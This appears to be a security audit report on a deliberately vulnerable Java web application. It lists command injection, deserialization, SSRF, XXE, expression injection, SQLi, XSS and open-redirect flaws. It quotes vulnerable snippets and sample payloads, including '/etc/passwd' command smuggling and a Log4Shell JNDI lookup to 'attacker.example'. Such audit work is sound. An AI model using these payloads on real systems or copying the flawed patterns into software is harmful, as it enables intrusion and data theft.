
## src/main/java/org/joychou/RMI/Server.java



### MEDIUM Unauthenticated RMI service exposed
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The code exports a remote object and binds it to the RMI registry on port 1099 without any authentication, authorization, or transport security. Any network client that can reach the host can look up the `Hello` service and invoke its remote methods, and can also perform unauthenticated RMI registry operations. Although the current `sayHello()` method only returns a static string, this is a concrete unauthenticated remote endpoint that can be abused for unauthorized remote invocation and denial of service.

## src/main/java/org/joychou/controller/CommandInject.java



### CRITICAL OS Command Injection via filepath query parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` query parameter is concatenated directly into a shell command executed by `sh -c`. An attacker can supply shell metacharacters such as `;`, `|`, backticks, or `$()` (for example, `?filepath=/tmp;cat /etc/passwd`) to break out of the intended `ls` command and execute arbitrary commands, resulting in remote code execution and full server compromise.

### CRITICAL OS Command Injection via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` header is read directly from the request and concatenated into a shell command. An attacker can send a crafted `Host` header containing shell metacharacters (for example, `Host: 127.0.0.1;cat /etc/passwd`) to execute arbitrary commands on the server, leading to remote code execution and full compromise.

## src/main/java/org/joychou/controller/Cors.java



### HIGH CORS misconfiguration: reflected Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:27`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: An attacker controls the `Origin` header from a malicious site. The server reflects it and also sends `Access-Control-Allow-Credentials: true`, so the browser will allow the malicious page to read the response and include the user's cookies. This can lead to cross-origin disclosure of sensitive data or session hijacking.

### LOW CORS misconfiguration: wildcard origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint allows any origin to read the response cross-origin. Although credentials are not explicitly allowed, a malicious page can still fetch and read the returned PII without user interaction. This is an overly permissive CORS policy and should be restricted to trusted origins.

## src/main/java/org/joychou/controller/Deserialize.java



### CRITICAL Unsafe Java deserialization of untrusted cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The endpoint deserializes attacker-controlled data from the `rememberMe` cookie with no validation or allowlist. An attacker can supply a Base64-encoded malicious Java serialized object containing a known gadget chain, such as Commons-Collections, causing arbitrary code execution during `readObject()`.

### MEDIUM Insecure deserialization via blacklist-based filtering
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
try {
    AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
    in.readObject();
    in.close();
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: This endpoint still deserializes untrusted cookie data and relies on a blacklist-style `ObjectInputStream` filter. Blacklists are inherently bypassable because new or less-common gadget chains and classes may not be blocked. A safer control would be a strict class allowlist or Java `ObjectInputFilter` with an allowlist. If a bypass exists, this can also lead to remote code execution.

### CRITICAL Unsafe Jackson polymorphic deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
    mapper.writeValueAsString(obj);
}
```
- **Explanation**: `enableDefaultTyping()` allows Jackson to instantiate arbitrary classes from untrusted JSON supplied in the `payload` request parameter. An attacker can provide a JSON payload with a type marker such as `@type` to instantiate dangerous classes, for example a JNDI-related class that triggers an attacker-controlled LDAP lookup, leading to remote code execution.

## src/main/java/org/joychou/controller/Fastjson.java



### [CRITICAL] Insecure Fastjson deserialization of untrusted input
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `/fastjson/deserialize` endpoint accepts an arbitrary JSON body and passes it directly to Fastjson. An attacker can include a Fastjson `@type` directive referencing a dangerous class (for example the `TemplatesImpl` gadget shown in the same file) to trigger arbitrary class instantiation and remote code execution. Fastjson autotype should be disabled, SafeMode enabled, a strict whitelist used, or Fastjson replaced with a safer JSON parser.

## src/main/java/org/joychou/controller/FileUpload.java



## src/main/java/org/joychou/controller/Jwt.java



### MEDIUM Sensitive JWT cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The authentication JWT is stored in a browser cookie that is marked `Secure` but not `HttpOnly`. Any script executed in the application's origin (for example via an XSS vulnerability) can read the cookie using `document.cookie` and exfiltrate the JWT, allowing an attacker to impersonate the user and access protected resources.

## src/main/java/org/joychou/controller/Log4j.java



### CRITICAL Log4j JNDI injection via logged user input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The endpoint accepts an untrusted `token` parameter and writes it directly to a Log4j logger. If the application uses a vulnerable Log4j 2.x version, an attacker can supply a payload such as `${jndi:ldap://attacker.example/Exploit}`. Log4j will perform a JNDI lookup during message formatting, allowing remote LDAP/RMI/DNS requests, potential remote code execution, or data exfiltration. This is the well-known Log4Shell vulnerability.

## src/main/java/org/joychou/controller/PathTraversal.java



### [CRITICAL] Path traversal leading to arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:45`
- **CWE**: CWE-22
- **Evidence**:
```
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `getImgBase64` by the unauthenticated `/path_traversal/vul` endpoint. An attacker can supply relative traversal sequences such as `../../etc/passwd` or absolute paths, depending on the operating system, to read arbitrary files from the server filesystem. The file contents are returned Base64-encoded in the HTTP response, enabling disclosure of sensitive files such as credentials, keys, configuration, or source code.

## src/main/java/org/joychou/controller/QLExpress.java



### CRITICAL Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
        System.out.println(r);
        return r.toString();
    }
```
- **Explanation**: The request body is passed directly to QLExpress `runner.execute` without sandboxing, allow-listing, or disabling dangerous operations. An attacker can submit a QLExpress expression that invokes arbitrary Java classes/methods (e.g., `Runtime.getRuntime().exec(...)`, `ProcessBuilder`, or remote class loading as shown in the comment), achieving remote code execution on the server. This can lead to full compromise, data theft, and lateral movement.

## src/main/java/org/joychou/controller/Rce.java



### CRITICAL OS command execution via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` query parameter is passed directly to `Runtime.exec`. An attacker can send a request such as `/rce/runtime/exec?cmd=id` to execute arbitrary operating-system commands on the server. Because the endpoint is a public GET endpoint with no authentication or input validation shown, this allows remote code execution and full server compromise.

### CRITICAL OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-controlled `cmd` value is passed to `/bin/sh -c`, enabling shell metacharacter injection. An attacker can request `/rce/ProcessBuilder?cmd=id` or use shell operators such as `;`, `|`, `&&`, or backticks to run arbitrary commands on the host, resulting in remote code execution.

### CRITICAL Remote code execution via JavaScript engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is inserted into a JavaScript `load()` call and evaluated by the JavaScript engine. An attacker can supply a malicious URL, for example `jsurl=http://attacker.example/payload.js`, and host a script that uses Java APIs such as `java.lang.Runtime.getRuntime().exec(...)`. This allows remote code execution on the server, and also enables server-side request forgery to internal endpoints.

### CRITICAL Unsafe deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The endpoint uses SnakeYAML’s default constructor, which permits arbitrary Java object instantiation through YAML tags. An attacker can send a malicious YAML payload containing Java class tags, such as `!!javax.script.ScriptEngineManager`, to instantiate dangerous objects and achieve remote code execution. The secure variant in the same file uses `SafeConstructor`, confirming that the default usage is unsafe.

### CRITICAL Code injection via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` query parameter is evaluated directly as Groovy code. Groovy can access Java classes and execute operating-system commands, so an attacker can send a payload such as `content="id".execute()` to run arbitrary commands on the server. This is an unauthenticated remote code execution vulnerability.

## src/main/java/org/joychou/controller/SQLI.java



### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
              Statement statement = con.createStatement();
              String sql = "select * from users where username = '" + username + "'";
              logger.info(sql);
              ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into a SQL query executed by a `Statement`. An attacker can supply input such as `' UNION SELECT ... --` or `' OR '1'='1` to execute arbitrary SQL, bypass authentication, enumerate or exfiltrate all user records, and potentially modify data.

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
              String sql = "select * from users where username = '" + username + "'";
              PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although a `PreparedStatement` is used, the user-controlled `username` value is concatenated into the SQL string before preparation. This provides no parameterization protection, so the endpoint is still vulnerable to SQL injection with the same impact as direct `Statement` injection.

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1</a>
       * <p>select * from users where username = 'joychou' or '1'='1' </p>
       */
      @GetMapping("/mybatis/vuln01")
      public List<User> mybatisVuln01(@RequestParam("username") String username) {
          return userMapper.findByUserNameVuln01(username);
      }
```
- **Explanation**: The endpoint forwards the raw `username` parameter to a MyBatis mapper method documented in this file as building SQL by embedding the value. An attacker can inject SQL such as `joychou' or '1'='1` to alter the query logic and return all user records.

### [CRITICAL] SQL Injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1</a>
       * <p>select * from users where username like '%joychou' or '1'='1%' </p>
       */
      @GetMapping("/mybatis/vuln02")
      public List<User> mybatisVuln02(@RequestParam("username") String username) {
          return userMapper.findByUserNameVuln02(username);
      }
```
- **Explanation**: The endpoint passes the raw `username` parameter to a MyBatis mapper method documented as constructing a `LIKE` query with unsanitized user input. An attacker can break out of the `LIKE` string and inject arbitrary SQL predicates, enabling data disclosure or query manipulation.

### [HIGH] SQL Injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--">http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--</a>
       * <p> select * from users order by id desc-- asc</p>
       */
      @GetMapping("/mybatis/orderby/vuln03")
      public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
          return userMapper.findByUserNameVuln03(sort);
      }
```
- **Explanation**: The `sort` parameter is passed directly to a MyBatis mapper method documented as using it in an `ORDER BY` clause. ORDER BY injection can be used to comment out or alter the query, extract data through boolean or time-based techniques, and manipulate query behavior.

### [HIGH] Sensitive Data Exposure
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```
              String res_name = rs.getString("username");
              String res_pwd = rs.getString("password");
              String info = String.format("%s: %s\n", res_name, res_pwd);
              result.append(info);
```
- **Explanation**: The endpoint returns the `password` field from the database directly in the HTTP response. The same pattern is repeated in the other JDBC endpoints. Any caller able to reach the endpoint can retrieve user credentials or password hashes, enabling account takeover, credential stuffing, or further compromise.

### [MEDIUM] Sensitive Information in Log File
- **File**: `src/main/java/org/joychou/controller/SQLI.java:74`
- **CWE**: CWE-532
- **Evidence**:
```
              String info = String.format("%s: %s\n", res_name, res_pwd);
              result.append(info);
              logger.info(info);
```
- **Explanation**: The code logs the username and password value at `INFO` level. The same pattern is repeated in the other JDBC endpoints. Anyone with access to application logs, log aggregation systems, or monitoring tools can recover user credentials or password hashes.

## src/main/java/org/joychou/controller/SSRF.java



### [CRITICAL] Server-Side Request Forgery via unvalidated URL in URLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:46`
- **CWE**: CWE-918
- **Evidence**:
```
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` without protocol, host, IP-range, or redirect validation. An attacker can supply `file:///etc/passwd`, `http://127.0.0.1:8080/...`, or cloud metadata URLs such as `http://169.254.169.254/...`, causing the server to read local files or access internal services and return the response.

### [CRITICAL] Server-Side Request Forgery and Local File Disclosure via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:130`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
```
- **Explanation**: `new URL(url).openStream()` accepts attacker-controlled URLs and supports non-HTTP protocols such as `file`. No SSRF hook or protocol restriction is applied before the request is made. An attacker can fetch local files or internal resources and receive the contents as an HTTP attachment.

### [HIGH] Server-Side Request Forgery via unvalidated URL in HttpURLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-supplied `url` is passed directly to `HttpUtils.HttpURLConnection` without validation. An attacker can make the server request internal hosts, internal APIs, or cloud metadata endpoints, enabling internal network access or information disclosure.

### [HIGH] Server-Side Request Forgery via unvalidated URL in HttpSyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The `url` parameter is forwarded directly to `HttpUtils.HttpAsyncClients` without SSRF protection. An attacker can target internal services or metadata endpoints and receive the response, enabling internal reconnaissance or credential theft.

### [HIGH] Server-Side Request Forgery via unvalidated URL in RestTemplateUrlBanRedirects
- **File**: `src/main/java/org/joychou/controller/SSRF.java:281`
- **CWE**: CWE-918
- **Evidence**:
```
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Although redirects may be disabled, the user-controlled `url` is still used to issue an HTTP request without host or IP validation. An attacker can directly request internal endpoints, internal APIs, or cloud metadata URLs.

### [HIGH] Server-Side Request Forgery via unvalidated URL in RestTemplateUrl
- **File**: `src/main/java/org/joychou/controller/SSRF.java:289`
- **CWE**: CWE-918
- **Evidence**:
```
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttp` without validation. If redirects are followed, an attacker can also use an external redirect to reach internal targets after an initial safe-looking request.

### [HIGH] Server-Side Request Forgery via unvalidated URL in hutoolHttp
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The user-supplied `url` is passed directly to Hutool’s `HttpUtil.get` without SSRF validation. An attacker can cause the server to request internal services or metadata endpoints and return the response.

### [HIGH] Server-Side Request Forgery via DNS Rebinding in DnsRebind
- **File**: `src/main/java/org/joychou/controller/SSRF.java:314`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The endpoint performs an SSRF check and then makes a second request to the same URL. The JVM negative DNS cache TTL is set to `0`, allowing an attacker-controlled DNS name to resolve to a safe IP during validation and an internal IP during the actual request. This bypasses the check and enables internal SSRF.

## src/main/java/org/joychou/controller/SSTI.java



### CRITICAL Server-Side Template Injection in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` query parameter is passed directly to `Velocity.evaluate()` without sanitization or sandboxing. Apache Velocity templates can execute arbitrary Java code, allowing an attacker to instantiate classes such as `java.lang.Runtime` and execute system commands. This enables remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java



### [CRITICAL] SpEL injection via user-controlled expression in /spel/vuln1
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` request parameter is passed directly to `SpelExpressionParser.parseExpression` and evaluated. An attacker can supply a malicious SpEL expression such as `T(java.lang.Runtime).getRuntime().exec('open -a Calculator')` to achieve remote code execution. This endpoint provides no input validation, sandboxing, or restricted evaluation context, so it allows arbitrary expression evaluation and command execution.

### [CRITICAL] SpEL injection via user-controlled template expression in /spel/vuln2
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The `value` request parameter is parsed as a SpEL template expression and evaluated using `StandardEvaluationContext`. Because `StandardEvaluationContext` permits type references and method invocation, an attacker can send an expression such as `#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}` to achieve remote code execution. The use of `TemplateParserContext` also means the attacker can embed the malicious SpEL payload inside `#{}`.

## src/main/java/org/joychou/controller/URLRedirect.java



### [MEDIUM] Open redirect via Spring view name
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated into a Spring `redirect:` view without validation. An attacker can request `/urlRedirect/redirect?url=https://evil.example` and cause the application to issue a redirect to the attacker-controlled external URL, enabling phishing, token theft, or bypassing user trust.

### [MEDIUM] Open redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is written directly to the `Location` response header. An attacker can supply an external URL such as `https://evil.example` and cause a 301 redirect to that site, enabling phishing or credential/token theft.

### [MEDIUM] Open redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect`. An attacker can supply an external URL and cause the application to issue a 302 redirect to the attacker-controlled destination, enabling phishing or token theft.

### [MEDIUM] Unvalidated internal redirect/forward
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The `url` parameter is used without validation to obtain a `RequestDispatcher` and forward the request. An attacker can specify internal paths such as `/WEB-INF/...` or restricted application endpoints, potentially reading internal resources or bypassing URL-based access controls that are not applied to forwarded requests.

## src/main/java/org/joychou/controller/XSS.java



### HIGH Reflected Cross-Site Scripting
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned without output encoding. If the response is rendered as HTML, an attacker can supply a malicious payload such as `<script>alert(1)</script>` in the URL, causing script execution in the victim’s browser. This can lead to session hijacking, credential theft, defacement, or other client-side attacks.

### HIGH Stored Cross-Site Scripting via Client-Controlled Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` cookie value is returned without output encoding. The `/stored/store` endpoint sets this cookie from an untrusted request parameter, allowing an attacker to cause a victim to store a malicious payload in the cookie by visiting a crafted URL. When the victim later requests `/stored/show`, the payload is rendered, resulting in stored cross-site scripting with persistent script execution and the same impact as reflected XSS.

## src/main/java/org/joychou/controller/XStreamRce.java



### [CRITICAL] Insecure deserialization via XStream with AnyTypePermission.ANY
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads an XML request body and passes it directly to XStream while explicitly allowing deserialization of any type via `AnyTypePermission.ANY`. An unauthenticated attacker can send a crafted XML payload that instantiates arbitrary Java objects and triggers dangerous gadget chains, leading to remote code execution.

## src/main/java/org/joychou/controller/XXE.java



### [CRITICAL] XXE with direct file disclosure
- **File**: `src/main/java/org/joychou/controller/XXE.java:242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              DocumentBuilder db = dbf.newDocumentBuilder();
              InputSource is = new InputSource(request.getInputStream());
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: The endpoint parses untrusted request input with `DocumentBuilder` without disabling DOCTYPE declarations or external entities. An attacker can send a malicious `DOCTYPE` with `SYSTEM` entities to read local files or reach internal services. Because the parsed node text is returned in the response, this allows unauthenticated arbitrary file disclosure, SSRF, and entity-expansion DoS.

### [HIGH] XXE in XMLReaderFactory endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created without setting `disallow-doctype-decl` or disabling external entities. An attacker can supply a malicious XML document with external entity declarations to trigger file read, SSRF, or entity-expansion DoS.

### [HIGH] XXE in JDOM2 SAXBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
              // org.jdom2.Document document
              builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The JDOM2 `SAXBuilder` is used with default settings that allow external entity resolution. A malicious XML payload can cause local file disclosure, SSRF, or DoS through entity expansion.

### [HIGH] XXE in dom4j SAXReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
              // org.dom4j.Document document
              reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used without hardening features. If the dom4j version permits external entities by default, an attacker can exploit this endpoint for XXE-based file read, SSRF, or DoS.

### [HIGH] XXE in SAXParserFactory endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser parser = spf.newSAXParser();
              parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is used without disabling DOCTYPE declarations or external entities. An attacker can send a malicious XML document to trigger external entity resolution, leading to file disclosure, SSRF, or DoS.

### [HIGH] XXE in Apache Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
              digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons `Digester` is used without disabling external entities. A malicious XML payload can cause XXE-based file read, SSRF, or entity-expansion DoS.

### [HIGH] XXE/XInclude file inclusion in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              dbf.setXIncludeAware(true);   // 支持XInclude
              dbf.setNamespaceAware(true);  // 支持XInclude
              DocumentBuilder db = dbf.newDocumentBuilder();
              StringReader sr = new StringReader(body);
              InputSource is = new InputSource(sr);
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is enabled for untrusted input without restrictions. An attacker can use `xi:include` with `file://` or `http://` hrefs to read local files or perform SSRF. The included content is also logged by `response(rootNodeList)`, enabling file disclosure through logs.

### [HIGH] XInclude file inclusion in purported secure DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:328`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
  
              dbf.setXIncludeAware(true);   // 支持XInclude
              dbf.setNamespaceAware(true);  // 支持XInclude
              dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
              dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
              dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
  
              DocumentBuilder db = dbf.newDocumentBuilder();
              StringReader sr = new StringReader(body);
              InputSource is = new InputSource(sr);
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: Although DOCTYPE declarations are disallowed, `setXIncludeAware(true)` still enables XInclude processing. An attacker can include external resources via `xi:include` hrefs, causing file read or SSRF. The included content is logged by `response(rootNodeList)`, so this is not fully mitigated.

### [HIGH] XXE in SAXParserFactory XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser saxParser = spf.newSAXParser();
              XMLReader xmlReader = saxParser.getXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from `SAXParserFactory` is used without disabling DOCTYPE declarations or external entities. A malicious XML payload can trigger external entity resolution, enabling file read, SSRF, or DoS.

### [HIGH] XXE via dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
              DocumentHelper.parseText(body); // parse xml
```
